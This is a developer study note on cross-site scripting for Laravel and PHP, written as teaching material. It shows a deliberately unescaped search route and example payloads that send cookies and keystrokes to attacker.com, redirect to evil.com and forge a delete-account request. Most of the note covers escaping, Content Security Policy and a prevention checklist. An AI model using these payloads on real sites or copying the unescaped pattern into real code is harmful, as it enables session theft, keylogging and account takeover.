# ⚡ XSS Attacks

#security #xss #attacks

> 📍 **You are here:** Phase 3 — Step 4 of 4 | [[Learning Path|← Back to Learning Path]]
> **Previous:** [[03 - CSRF Attacks]] | **Next:** [[04 - Authentication/02 - Password Hashing]]

**Related:** [[01 - Security Overview]] | [[03 - CSRF Attacks]] | [[01 - Foundations/03 - Cookies and Sessions]]

---

## What Is XSS?

**Cross-Site Scripting** — an attacker injects malicious JavaScript into your page that runs in other users' browsers.

XSS is the **most dangerous** web vulnerability because it bypasses all other protections.

---

## How It Happens

**Vulnerable code:**
```php
Route::get('/search', function (Request $request) {
    $query = $request->input('q');
    return "<h1>Results for: {$query}</h1>";  // ← NO ESCAPING!
});
```

**Attacker's URL:**
```
http://yoursite.com/search?q=<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>
```

**Rendered to victim's browser:**
```html
<h1>Results for: <script>fetch('http://attacker.com/steal?c='+document.cookie)</script></h1>
```

The script runs as if it's part of your site. **Same origin. Full access.**

---

## What XSS Can Do

```javascript
// 1. Steal cookies (if NOT HttpOnly)
document.cookie

// 2. Read CSRF token from DOM (even WITH HttpOnly cookies)
document.querySelector('[name="_token"]').value

// 3. Make authenticated requests WITH the stolen token
fetch('/delete-account', {
    method: 'POST',
    body: '_token=' + document.querySelector('[name="_token"]').value
})

// 4. Redirect to phishing page
window.location = 'http://evil.com/fake-login'

// 5. Keylog form inputs
document.querySelectorAll('input').forEach(i => {
    i.addEventListener('input', e => {
        fetch('http://attacker.com/log?k=' + e.target.value)
    })
})
```

---

## Why XSS Defeats Everything

| Protection | Against CSRF | Against XSS? |
|------------|-------------|--------------|
| CSRF tokens | ✅ Blocks | ✗ XSS reads token from DOM |
| HttpOnly cookies | ✅ Hides cookie from JS | ✅ Prevents cookie theft, but... |
| | | ✗ XSS can still MAKE requests |
| Same-Origin Policy | ✅ Blocks other domains | ✗ XSS runs ON your domain |

**Once XSS exists, the game is over.** The attacker has full same-origin access.

---

## Prevention: Escaping Output

The rule: **never put unescaped user input into HTML.**

```php
// VULNERABLE — raw PHP
echo "<p>" . $userInput . "</p>";

// SAFE — PHP function
echo "<p>" . htmlspecialchars($userInput, ENT_QUOTES, 'UTF-8') . "</p>";
```

```blade
{{-- SAFE — Blade auto-escapes with htmlspecialchars --}}
<p>{{ $userInput }}</p>

{{-- DANGEROUS — unescaped output (only use with trusted, pre-sanitized content) --}}
<p>{!! $userInput !!}</p>
```

**Blade's `{{ }}` is your best friend.** It always escapes.

---

## Prevention: Content Security Policy (CSP)

CSP is an HTTP header that tells the browser which scripts are allowed to run:

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.trusted.com
```

This prevents injected inline scripts from running at all, even if XSS occurs.

```php
// In Laravel middleware
$response->headers->set('Content-Security-Policy', "default-src 'self'");
```

---

## Three Types of XSS

| Type | Where Payload Is Stored | Example |
|------|------------------------|---------|
| **Reflected** | URL parameter, reflected in response | `/search?q=<script>...` |
| **Stored** | Saved in database, shown to all users | Bio field with `<script>` |
| **DOM-based** | Manipulates DOM via JavaScript | `location.hash` read unsafely |

**Stored XSS is most dangerous** — it runs for every user who views the infected content.

---

## Practical Checklist

```
[ ] Use Blade {{ }} for all user-generated content
[ ] Never use {!! !!} unless content is pre-sanitized
[ ] Validate file upload types (don't allow .html uploads)
[ ] Set Content-Security-Policy header
[ ] Use HttpOnly cookies (limits damage if XSS occurs)
[ ] Sanitize rich text (use a library like HTMLPurifier)
```

---
> 📍 **You are here:** Phase 3 — Step 4 of 4 | [[Learning Path|← Back to Learning Path]]
> **Previous:** [[03 - CSRF Attacks]] | **Next:** [[04 - Authentication/02 - Password Hashing]]
## See Also

- [[Security Overview]] — layered defense model
- [[CSRF Attacks]] — why XSS defeats CSRF tokens
- [[10 - References & Cheatsheets/Security Checklist]]
